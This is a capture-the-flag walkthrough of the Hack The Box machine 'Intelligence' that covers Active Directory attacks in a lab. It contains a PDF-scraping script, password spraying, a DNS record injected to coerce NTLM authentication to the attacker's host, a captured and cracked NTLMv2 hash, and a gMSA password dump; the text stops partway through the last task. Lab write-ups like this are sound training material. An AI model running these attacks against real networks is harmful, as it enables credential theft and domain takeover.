# Intelligence

[Machine link](https://app.hackthebox.com/machines/Intelligence)

![Machine Badge](https://img.shields.io/badge/Machine-Intelligence-yellow)
![OS](https://img.shields.io/badge/OS-Windows-blue)
![Difficulty](https://img.shields.io/badge/Difficulty-Medium-yellow)

| Property         | Value                                                           |
| ---------------- | --------------------------------------------------------------- |
| **OS**           | Windows                                                         |
| **Difficulty**   | Medium                                                          |
| **Release Date** | 2021-07-03                                                      |
| **Retire Date**  | 2021-11-27                                                      |
| **IP**           | `10.129.95.154`                                                 |
| **Techniques**   | Date-based PDF scraping & metadata extraction (`PyPDF2`), User enum (`kerbrute`), Password spraying (`netexec`), DNS record injection (`dnstool.py`), HTTP NTLM coercion (`Responder`), NTLMv2 cracking (`hashcat`), BloodHound (`bloodhound-python`), gMSA password dump (`gMSADumper`), Constrained Delegation / S4U2 (`getST.py`), Kerberos auth (`wmiexec.py -k`) |
| **Tags**         | `#windows` `#activedirectory` `#smb` `#dns` `#ntlm-coercion` `#responder` `#gmsa` `#delegation` `#kerberos` |

---

## Summary

**Intelligence** is a medium difficulty Windows machine that showcases a number of common attacks in an Active Directory environment. After retrieving internal PDF documents stored on the web server (by brute-forcing a common naming scheme) and inspecting their contents and metadata, which reveal a default password and a list of potential AD users, password spraying leads to the discovery of a valid user account, granting initial foothold on the system. A scheduled PowerShell script that sends authenticated requests to web servers based on their hostname is discovered; by adding a custom DNS record, it is possible to force a request that can be intercepted to capture the hash of a second user, which is easily crackable. This user is allowed to read the password of a group managed service account, which in turn has constrained delegation access to the domain controller, resulting in a shell with administrative privileges.

---

## Enumeration

### Nmap Scan

```bash
❯ nmap -sC -sV 10.129.95.154
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-31 13:25 +0100
Nmap scan report for 10.129.95.154
Host is up (0.17s latency).
Not shown: 988 filtered tcp ports (no-response)
PORT     STATE SERVICE           VERSION
53/tcp   open  domain            Simple DNS Plus
80/tcp   open  http              Microsoft IIS httpd 10.0
| http-methods:
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: Intelligence
88/tcp   open  kerberos-sec      Microsoft Windows Kerberos (server time: 2026-12-31 19:25:23Z)
135/tcp  open  msrpc             Microsoft Windows RPC
139/tcp  open  netbios-ssn       Microsoft Windows netbios-ssn
389/tcp  open  ldap              Microsoft Windows Active Directory LDAP (Domain: intelligence.htb, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http        Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ldapssl?
3268/tcp open  ldap              Microsoft Windows Active Directory LDAP (Domain: intelligence.htb, Site: Default-First-Site-Name)
3269/tcp open  globalcatLDAPssl?
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows
```

```bash
❯ echo "10.129.95.154 intelligence.htb" | sudo tee -a /etc/hosts
10.129.95.154 intelligence.htb
```

### Task 1

**What is the domain name for the domain that Intelligence is a domain controller for?**

```bash
❯ netexec smb 10.129.95.154
SMB         10.129.95.154   445    DC               [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC) (domain:intelligence.htb) (signing:True) (SMBv1:None) (Null Auth:True)
```

**ans:** `intelligence.htb`

### Task 2

**What is the relative path of the directory on the website that holds PDFs with a date-based naming scheme?**

From the webpage we can see two download buttons

**ans:** `/documents`

### Task 3

**What is the default password for new accounts at Intelligence Corp?**

Noticing the only difference in the pdf url is the date we can guess them, I changed the day of the month and got several. Like `http://intelligence.htb/documents/2020-12-30-upload.pdf` talked about **Internal IT Update**

With this let's create scripts to enumerate for more

```bash
❯ nvim findpdfs.py
❯ cat findpdfs.py
#!/usr/bin/env python3

import datetime

import requests

t = datetime.datetime(2020, 1, 1)
end = datetime.datetime(2021, 7, 4)

while True:
    url = t.strftime("http://intelligence.htb/documents/%Y-%m-%d-upload.pdf")
    resp = requests.get(url)
    if resp.status_code == 200:
        print(url)
    t = t + datetime.timedelta(days=1)
    if t >= end:
        break
http://intelligence.htb/documents/2020-01-01-upload.pdf
http://intelligence.htb/documents/2020-01-02-upload.pdf
http://intelligence.htb/documents/2020-01-04-upload.pdf
http://intelligence.htb/documents/2020-01-10-upload.pdf
http://intelligence.htb/documents/2020-01-20-upload.pdf
http://intelligence.htb/documents/2020-01-22-upload.pdf
http://intelligence.htb/documents/2020-01-23-upload.pdf
http://intelligence.htb/documents/2020-01-25-upload.pdf
http://intelligence.htb/documents/2020-01-30-upload.pdf
http://intelligence.htb/documents/2020-02-11-upload.pdf
http://intelligence.htb/documents/2020-02-17-upload.pdf
http://intelligence.htb/documents/2020-02-23-upload.pdf
http://intelligence.htb/documents/2020-02-24-upload.pdf
http://intelligence.htb/documents/2020-02-28-upload.pdf
http://intelligence.htb/documents/2020-03-04-upload.pdf
http://intelligence.htb/documents/2020-03-05-upload.pdf
http://intelligence.htb/documents/2020-03-12-upload.pdf
http://intelligence.htb/documents/2020-03-13-upload.pdf
http://intelligence.htb/documents/2020-03-17-upload.pdf
http://intelligence.htb/documents/2020-03-21-upload.pdf
http://intelligence.htb/documents/2020-04-02-upload.pdf
http://intelligence.htb/documents/2020-04-04-upload.pdf
http://intelligence.htb/documents/2020-04-15-upload.pdf
http://intelligence.htb/documents/2020-04-23-upload.pdf
http://intelligence.htb/documents/2020-05-01-upload.pdf
http://intelligence.htb/documents/2020-05-03-upload.pdf
http://intelligence.htb/documents/2020-05-07-upload.pdf
http://intelligence.htb/documents/2020-05-11-upload.pdf
http://intelligence.htb/documents/2020-05-17-upload.pdf
http://intelligence.htb/documents/2020-05-20-upload.pdf
http://intelligence.htb/documents/2020-05-21-upload.pdf
http://intelligence.htb/documents/2020-05-24-upload.pdf
http://intelligence.htb/documents/2020-05-29-upload.pdf
http://intelligence.htb/documents/2020-06-02-upload.pdf
http://intelligence.htb/documents/2020-06-03-upload.pdf
http://intelligence.htb/documents/2020-06-04-upload.pdf
http://intelligence.htb/documents/2020-06-07-upload.pdf
http://intelligence.htb/documents/2020-06-08-upload.pdf
http://intelligence.htb/documents/2020-06-12-upload.pdf
http://intelligence.htb/documents/2020-06-14-upload.pdf
http://intelligence.htb/documents/2020-06-15-upload.pdf
http://intelligence.htb/documents/2020-06-21-upload.pdf
http://intelligence.htb/documents/2020-06-22-upload.pdf
http://intelligence.htb/documents/2020-06-25-upload.pdf
http://intelligence.htb/documents/2020-06-26-upload.pdf
http://intelligence.htb/documents/2020-06-28-upload.pdf
http://intelligence.htb/documents/2020-06-30-upload.pdf
http://intelligence.htb/documents/2020-07-02-upload.pdf
http://intelligence.htb/documents/2020-07-06-upload.pdf
http://intelligence.htb/documents/2020-07-08-upload.pdf
http://intelligence.htb/documents/2020-07-20-upload.pdf
http://intelligence.htb/documents/2020-07-24-upload.pdf
http://intelligence.htb/documents/2020-08-01-upload.pdf
http://intelligence.htb/documents/2020-08-03-upload.pdf
http://intelligence.htb/documents/2020-08-09-upload.pdf
http://intelligence.htb/documents/2020-08-19-upload.pdf
http://intelligence.htb/documents/2020-08-20-upload.pdf
http://intelligence.htb/documents/2020-09-02-upload.pdf
http://intelligence.htb/documents/2020-09-04-upload.pdf
http://intelligence.htb/documents/2020-09-05-upload.pdf
http://intelligence.htb/documents/2020-09-06-upload.pdf
http://intelligence.htb/documents/2020-09-11-upload.pdf
http://intelligence.htb/documents/2020-09-13-upload.pdf
http://intelligence.htb/documents/2020-09-16-upload.pdf
http://intelligence.htb/documents/2020-09-22-upload.pdf
http://intelligence.htb/documents/2020-09-27-upload.pdf
http://intelligence.htb/documents/2020-09-29-upload.pdf
http://intelligence.htb/documents/2020-09-30-upload.pdf
http://intelligence.htb/documents/2020-10-05-upload.pdf
http://intelligence.htb/documents/2020-10-19-upload.pdf
http://intelligence.htb/documents/2020-11-01-upload.pdf
http://intelligence.htb/documents/2020-11-03-upload.pdf
http://intelligence.htb/documents/2020-11-06-upload.pdf
http://intelligence.htb/documents/2020-11-10-upload.pdf
http://intelligence.htb/documents/2020-11-11-upload.pdf
http://intelligence.htb/documents/2020-11-13-upload.pdf
http://intelligence.htb/documents/2020-11-24-upload.pdf
http://intelligence.htb/documents/2020-11-30-upload.pdf
http://intelligence.htb/documents/2020-12-10-upload.pdf
http://intelligence.htb/documents/2020-12-15-upload.pdf
http://intelligence.htb/documents/2020-12-20-upload.pdf
http://intelligence.htb/documents/2020-12-24-upload.pdf
http://intelligence.htb/documents/2020-12-28-upload.pdf
http://intelligence.htb/documents/2020-12-30-upload.pdf
http://intelligence.htb/documents/2021-01-03-upload.pdf
http://intelligence.htb/documents/2021-01-14-upload.pdf
http://intelligence.htb/documents/2021-01-25-upload.pdf
http://intelligence.htb/documents/2021-01-30-upload.pdf
http://intelligence.htb/documents/2021-02-10-upload.pdf
http://intelligence.htb/documents/2021-02-13-upload.pdf
http://intelligence.htb/documents/2021-02-21-upload.pdf
http://intelligence.htb/documents/2021-02-25-upload.pdf
http://intelligence.htb/documents/2021-03-01-upload.pdf
http://intelligence.htb/documents/2021-03-07-upload.pdf
http://intelligence.htb/documents/2021-03-10-upload.pdf
http://intelligence.htb/documents/2021-03-18-upload.pdf
http://intelligence.htb/documents/2021-03-21-upload.pdf
http://intelligence.htb/documents/2021-03-25-upload.pdf
http://intelligence.htb/documents/2021-03-27-upload.pdf
```

Now we search for keywords

```bash
❯ nvim keysearch.py
❯ cat keysearch.py
#!/usr/bin/env python3

import datetime
import io

import PyPDF2
import requests

t = datetime.datetime(2020, 1, 1)
end = datetime.datetime(2021, 7, 4)
keywords = [
    "user",
    "password",
    "account",
    "intelligence",
    "htb",
    "login",
    "service",
    "new",
]
users = set()

while t < end:
    url = t.strftime("http://intelligence.htb/documents/%Y-%m-%d-upload.pdf")
    resp = requests.get(url)

    if resp.status_code == 200:
        with io.BytesIO(resp.content) as data:
            pdf = PyPDF2.PdfReader(data)

            if pdf.metadata and pdf.metadata.get("/Creator"):
                users.add(pdf.metadata["/Creator"])

            for page in pdf.pages:
                text = page.extract_text() or ""

                if any(k in text.lower() for k in keywords):
                    print(f"==={url}===\n{text}")

    t += datetime.timedelta(days=1)

with open("users", "w") as f:
    f.write("\n".join(sorted(users)))
❯ python3 -m venv pdf-env
❯ ls
findpdfs.py  keysearch.py  pdf-env
❯ source pdf-env/bin/activate
```

and install necessary modules

```bash
❯ python3 keysearch.py
===http://intelligence.htb/documents/2020-06-04-upload.pdf===
New Account Guide
Welcome to Intelligence Corp!
Please login using your username and the default password of:
NewIntelligenceCorpUser9876
After logging in please change your password as soon as possible.
===http://intelligence.htb/documents/2020-12-30-upload.pdf===
Internal IT Update
There has recently been some outages on our web servers. Ted has gotten a
script in place to help notify us if this happens again.
Also, after discussion following our recent security audit we are in the process
of locking down our service accounts.
```

**ans:** `NewIntelligenceCorpUser9876`

### Task 4

**What user has left their password as the default password?**

Let's use kerbrute to enumerate for valid users

```bash
❯ kerbrute userenum --dc 10.129.95.154 -d intelligence.htb users

    __             __               __
   / /_____  _____/ /_  _______  __/ /____
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/

Version: v1.0.3 (9dad6e1) - 01/01/27 - Ronnie Flathers @ropnop

2027/01/01 03:51:52 >  Using KDC(s):
2027/01/01 03:51:52 >   10.129.95.154:88

2027/01/01 03:51:53 >  [+] VALID USERNAME:       Darryl.Harris@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       Brian.Morris@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       David.Mcbride@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       David.Reed@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       Danny.Matthews@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       Ian.Duncan@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       David.Wilson@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       Brian.Baker@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       Daniel.Shelton@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       Anita.Roberts@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       Jason.Patterson@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       Jessica.Moody@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       Jason.Wright@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       Richard.Williams@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       Kaitlyn.Zimmerman@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       Kelly.Long@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       Jose.Williams@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       Jennifer.Thomas@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       John.Coleman@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       Nicole.Brock@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       Samuel.Richardson@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       Scott.Scott@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       Teresa.Williamson@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       Stephanie.Young@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       Thomas.Hall@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       Tiffany.Molina@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       Thomas.Valenzuela@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       Veronica.Patel@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       William.Lee@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       Travis.Evans@intelligence.htb
2027/01/01 03:51:53 >  [+] VALID USERNAME:       Travis.Evans@intelligence.htb
2027/01/01 03:51:53 >  Done! Tested 30 usernames (30 valid) in 0.582 seconds
```

I copy the output to a file to filter out the usernames:

```bash
❯ nvim users
❯ grep 'VALID USERNAME:' users | awk '{print $NF}' | cut -d@ -f1 | tr A-Z a-z
darryl.harris
brian.morris
david.mcbride
david.reed
danny.matthews
ian.duncan
david.wilson
brian.baker
daniel.shelton
anita.roberts
jason.patterson
jessica.moody
jason.wright
richard.williams
kaitlyn.zimmerman
kelly.long
jose.williams
jennifer.thomas
john.coleman
nicole.brock
samuel.richardson
scott.scott
teresa.williamson
stephanie.young
thomas.hall
tiffany.molina
thomas.valenzuela
veronica.patel
william.lee
travis.evans
```

Then check for valid ones with netexec

```bash
❯ nvim users
❯ netexec smb intelligence.htb -u users -p 'NewIntelligenceCorpUser9876' --continue-on-success --no-brute
SMB         10.129.95.154   445    DC               [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC) (domain:intelligence.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.95.154   445    DC               [-] intelligence.htb\darryl.harris:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\brian.morris:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\david.mcbride:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\david.reed:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\danny.matthews:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\ian.duncan:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\david.wilson:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\brian.baker:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\daniel.shelton:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\anita.roberts:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\jason.patterson:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\jessica.moody:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\jason.wright:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\richard.williams:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\kaitlyn.zimmerman:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\kelly.long:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\jose.williams:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\jennifer.thomas:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\john.coleman:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\nicole.brock:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\samuel.richardson:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\scott.scott:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\teresa.williamson:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\stephanie.young:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\thomas.hall:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [+] intelligence.htb\tiffany.molina:NewIntelligenceCorpUser9876
SMB         10.129.95.154   445    DC               [-] intelligence.htb\thomas.valenzuela:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\veronica.patel:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\william.lee:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
SMB         10.129.95.154   445    DC               [-] intelligence.htb\travis.evans:NewIntelligenceCorpUser9876 STATUS_LOGON_FAILURE
```

**ans:** `tiffany.molina`

### Task 5

**What is the name of the SMB share that holds home directories for users on Intelligence?**

```bash
❯ crackmapexec smb intelligence.htb -u 'tiffany.molina' -p 'NewIntelligenceCorpUser9876' --shares
SMB         intelligence.htb 445    DC               [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC) (domain:intelligence.htb) (signing:True) (SMBv1:False)
SMB         intelligence.htb 445    DC               [+] intelligence.htb\tiffany.molina:NewIntelligenceCorpUser9876
SMB         intelligence.htb 445    DC               [+] Enumerated shares
SMB         intelligence.htb 445    DC               Share           Permissions     Remark
SMB         intelligence.htb 445    DC               -----           -----------     ------
SMB         intelligence.htb 445    DC               ADMIN$                          Remote Admin
SMB         intelligence.htb 445    DC               C$                              Default share
SMB         intelligence.htb 445    DC               IPC$            READ            Remote IPC
SMB         intelligence.htb 445    DC               IT              READ
SMB         intelligence.htb 445    DC               NETLOGON        READ            Logon server share
SMB         intelligence.htb 445    DC               SYSVOL          READ            Logon server share
SMB         intelligence.htb 445    DC               Users           READ

❯ smbclient //10.129.95.154/Users -U 'tiffany.molina'
Password for [WORKGROUP\tiffany.molina]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                  DR        0  Mon Apr 19 02:20:26 2021
  ..                                 DR        0  Mon Apr 19 02:20:26 2021
  Administrator                       D        0  Mon Apr 19 01:18:39 2021
  All Users                       DHSrn        0  Sat Sep 15 08:21:46 2018
  Default                           DHR        0  Mon Apr 19 03:17:40 2021
  Default User                    DHSrn        0  Sat Sep 15 08:21:46 2018
  desktop.ini                       AHS      174  Sat Sep 15 08:11:27 2018
  Public                             DR        0  Mon Apr 19 01:18:39 2021
  Ted.Graves                          D        0  Mon Apr 19 02:20:26 2021
  Tiffany.Molina                      D        0  Mon Apr 19 01:51:46 2021
```

**ans:** `users`

### Task 6: User Flag

**Submit the flag located on the Tiffany.Molina user's desktop.**

```bash
smb: \> cd Tiffany.Molina\
smb: \Tiffany.Molina\> ls
  .                                   D        0  Mon Apr 19 01:51:46 2021
  ..                                  D        0  Mon Apr 19 01:51:46 2021
  AppData                            DH        0  Mon Apr 19 01:51:46 2021
  Application Data                DHSrn        0  Mon Apr 19 01:51:46 2021
  Cookies                         DHSrn        0  Mon Apr 19 01:51:46 2021
  Desktop                            DR        0  Mon Apr 19 01:51:46 2021
  Documents                          DR        0  Mon Apr 19 01:51:46 2021
  Downloads                          DR        0  Sat Sep 15 08:12:33 2018
  Favorites                          DR        0  Sat Sep 15 08:12:33 2018
  Links                              DR        0  Sat Sep 15 08:12:33 2018
  Local Settings                  DHSrn        0  Mon Apr 19 01:51:46 2021
  Music                              DR        0  Sat Sep 15 08:12:33 2018
  My Documents                    DHSrn        0  Mon Apr 19 01:51:46 2021
  NetHood                         DHSrn        0  Mon Apr 19 01:51:46 2021
  NTUSER.DAT                        AHn   131072  Thu Dec 31 20:31:17 2026
  ntuser.dat.LOG1                   AHS    86016  Mon Apr 19 01:51:46 2021
  ntuser.dat.LOG2                   AHS        0  Mon Apr 19 01:51:46 2021
  NTUSER.DAT{6392777f-a0b5-11eb-ae6e-000c2908ad93}.TM.blf    AHS    65536  Mon Apr 19 01:51:46 2021
  NTUSER.DAT{6392777f-a0b5-11eb-ae6e-000c2908ad93}.TMContainer00000000000000000001.regtrans-ms    AHS   524288  Mon Apr 19 01:51:46 2021
  NTUSER.DAT{6392777f-a0b5-11eb-ae6e-000c2908ad93}.TMContainer00000000000000000002.regtrans-ms    AHS   524288  Mon Apr 19 01:51:46 2021
  ntuser.ini                        AHS       20  Mon Apr 19 01:51:46 2021
  Pictures                           DR        0  Sat Sep 15 08:12:33 2018
  Recent                          DHSrn        0  Mon Apr 19 01:51:46 2021
  Saved Games                         D        0  Sat Sep 15 08:12:33 2018
  SendTo                          DHSrn        0  Mon Apr 19 01:51:46 2021
  Start Menu                      DHSrn        0  Mon Apr 19 01:51:46 2021
  Templates                       DHSrn        0  Mon Apr 19 01:51:46 2021
  Videos                             DR        0  Sat Sep 15 08:12:33 2018

                3770367 blocks of size 4096. 1446425 blocks available
smb: \Tiffany.Molina\> cd Desktop\
smb: \Tiffany.Molina\Desktop\> ls
  .                                  DR        0  Mon Apr 19 01:51:46 2021
  ..                                 DR        0  Mon Apr 19 01:51:46 2021
  user.txt                           AR       34  Thu Dec 31 20:22:00 2026

                3770367 blocks of size 4096. 1446425 blocks available
smb: \Tiffany.Molina\Desktop\> get user.txt
getting file \Tiffany.Molina\Desktop\user.txt of size 34 as user.txt (0.1 KiloBytes/sec) (average 0.1 KiloBytes/sec)
smb: \Tiffany.Molina\Desktop\> exit
❯ cat user.txt
0144…723b
```

### Task 7

**What is the name of the PowerShell script in the SMB Share that Tiffany.Molina can access and contains a comment saying that it runs every 5 minutes?**

```bash
❯ smbclient //10.129.95.154/It -U 'tiffany.molina'
Password for [WORKGROUP\tiffany.molina]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Mon Apr 19 01:50:55 2021
  ..                                  D        0  Mon Apr 19 01:50:55 2021
  downdetector.ps1                    A     1046  Mon Apr 19 01:50:55 2021

                3770367 blocks of size 4096. 1446420 blocks available
smb: \> get downdetector.ps1
getting file \downdetector.ps1 of size 1046 as downdetector.ps1 (1.6 KiloBytes/sec) (average 1.6 KiloBytes/sec)
smb: \> exit
❯ cat downdetector.ps1
��# Check web server status. Scheduled to run every 5min
Import-Module ActiveDirectory
foreach($record in Get-ChildItem "AD:DC=intelligence.htb,CN=MicrosoftDNS,DC=DomainDnsZones,DC=intelligence,DC=htb" | Where-Object Name -like "web*")  {
try {
$request = Invoke-WebRequest -Uri "http://$($record.Name)" -UseDefaultCredentials
if(.StatusCode -ne 200) {
Send-MailMessage -From 'Ted Graves <Ted.Graves@intelligence.htb>' -To 'Ted Graves <Ted.Graves@intelligence.htb>' -Subject "Host: $($record.Name) is down"
}
} catch {}
}
```

**ans:** `downdetector.ps1`

### Task 8

**What is the Ted.Graves user's password?**

```bash
python3 dnstool.py -u 'intelligence\Tiffany.Molina' -p NewIntelligenceCorpUser9876 10.129.95.154 -a add -r webb -d 10.10.15.70 -t A

❯ sudo responder -I tun0
[HTTP] NTLMv2 Client   : 10.129.95.154
[HTTP] NTLMv2 Username : intelligence\Ted.Graves
[HTTP] NTLMv2 Hash     : TED.GRAVES::intelligence:795ed731100fa3bf:ec36e05d2f850c3191b90ce10efbd308:0101000000000000c9381448f792d7018bc129454a682e4000000000020008004b0054005000330001001e00570049004e002d0046005500450036004f00300059003800440049003200040014004b005400500033002e004c004f00430041004c0003003400570049004e002d0046005500450036004f003000590038004400490032002e004b005400500033002e004c004f00430041004c00050014004b005400500033002e004c004f00430041004c000800300030000000000000000000000000200000579bf3be75b46eda9826b9b1c8b2518795d25e61038c5c91f8a10a3dfb9ac4b70a0010000000000000000000000000000000000009003c0048005400540050002f007700650062002d0030007800640066002e0069006e00740065006c006c006900670065006e00630065002e006800740062000000000000000000
```

I crack the hash using hashcat

```bash
❯ hashcat -a 0 graves.hash /usr/share/wordlists/rockyou.txt
hashcat (v7.1.2) starting in autodetect mode

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

TED.GRAVES::intelligence:795ed731100fa3bf:ec36e05d2f850c3191b90ce10efbd308:0101000000000000c9381448f792d7018bc129454a682e4000000000020008004b0054005000330001001e00570049004e002d0046005500450036004f0030005900
3800440049003200040014004b005400500033002e004c004f00430041004c0003003400570049004e002d0046005500450036004f003000590038004400490032002e004b005400500033002e004c004f00430041004c00050014004b005400500033002e004c0
04f00430041004c000800300030000000000000000000000000200000579bf3be75b46eda9826b9b1c8b2518795d25e61038c5c91f8a10a3dfb9ac4b70a0010000000000000000000000000000000000009003c0048005400540050002f007700650062002d0030
007800640066002e0069006e00740065006c006c006900670065006e00630065002e006800740062000000000000000000:Mr.Teddy
```

**ans:** `Mr.Teddy`

### Task 9

**What permissions does the itsupport group have over the svc_int user?**

```bash
❯ bloodhound-python -d intelligence.htb -u Ted.Graves -p Mr.Teddy -ns 10.129.95.154 -c All
INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
INFO: Found AD domain: intelligence.htb
INFO: Getting TGT for user
WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: [Errno Connection error (dc.intelligence.htb:88)] [Errno -2] Name or service not known
INFO: Connecting to LDAP server: dc.intelligence.htb
INFO: Testing resolved hostname connectivity dead:beef::1d0
INFO: Trying LDAP connection to dead:beef::1d0
INFO: Testing resolved hostname connectivity dead:beef::a16a:3f06:2d26:471
INFO: Trying LDAP connection to dead:beef::a16a:3f06:2d26:471
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to GC LDAP server: dc.intelligence.htb
INFO: Connecting to LDAP server: dc.intelligence.htb
INFO: Testing resolved hostname connectivity dead:beef::1d0
INFO: Trying LDAP connection to dead:beef::1d0
INFO: Testing resolved hostname connectivity dead:beef::a16a:3f06:2d26:471
INFO: Trying LDAP connection to dead:beef::a16a:3f06:2d26:471
INFO: Found 43 users
INFO: Found 55 groups
INFO: Found 2 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: dc.intelligence.htb
INFO: Done in 00M 39S
❯ ls
20270101052035_computers.json   20270101052035_domains.json  20270101052035_groups.json  20270101052035_users.json  downdetector.ps1  hits.json        krbrelayx  pdfs   user.txt
20270101052035_containers.json  20270101052035_gpos.json     20270101052035_ous.json     day
```

I started `bloodhound` gui and uploaded the json to view the graph

```bash
❯ bloodhound-start
 [+] BloodHound is set up

┏━(Message from Kali developers)
┃
┃ [*] Web UI: http://127.0.0.1:8080
┃ [i] You might need to refresh your browser once it opens
┃
┃  Default credentials:
┃    user: admin
┃    password: admin
┃
┗━
```

**ans:** `ReadGMSAPassword`

### Task 10

**What permission does the svc_int account have over the DC?**

I use `gMSADumper` to retrieve the gMSA password hash:

```bash
❯ git clone https://github.com/micahvandeusen/gMSADumper
Cloning into 'gMSADumper'...
remote: Enumerating objects: 54, done.
remote: Counting objects: 100% (54/54), done.
remote: Compressing objects: 100% (38/38), done.
remote: Total 54 (delta 22), reused 38 (delta 14), pack-reused 0 (from 0)
Receiving objects: 100% (54/54), 38.35 KiB | 136.00 KiB/s, done.
Resolving deltas: 100% (22/22), done.
❯ cd gMSADumper
❯ ls
❯ python gMSADumper.py -u Ted.Graves -p Mr.Teddy -d intelligence.htb -l 10.129.95.154
Users or groups who can read password for svc_int$:
 > DC$
 > itsupport
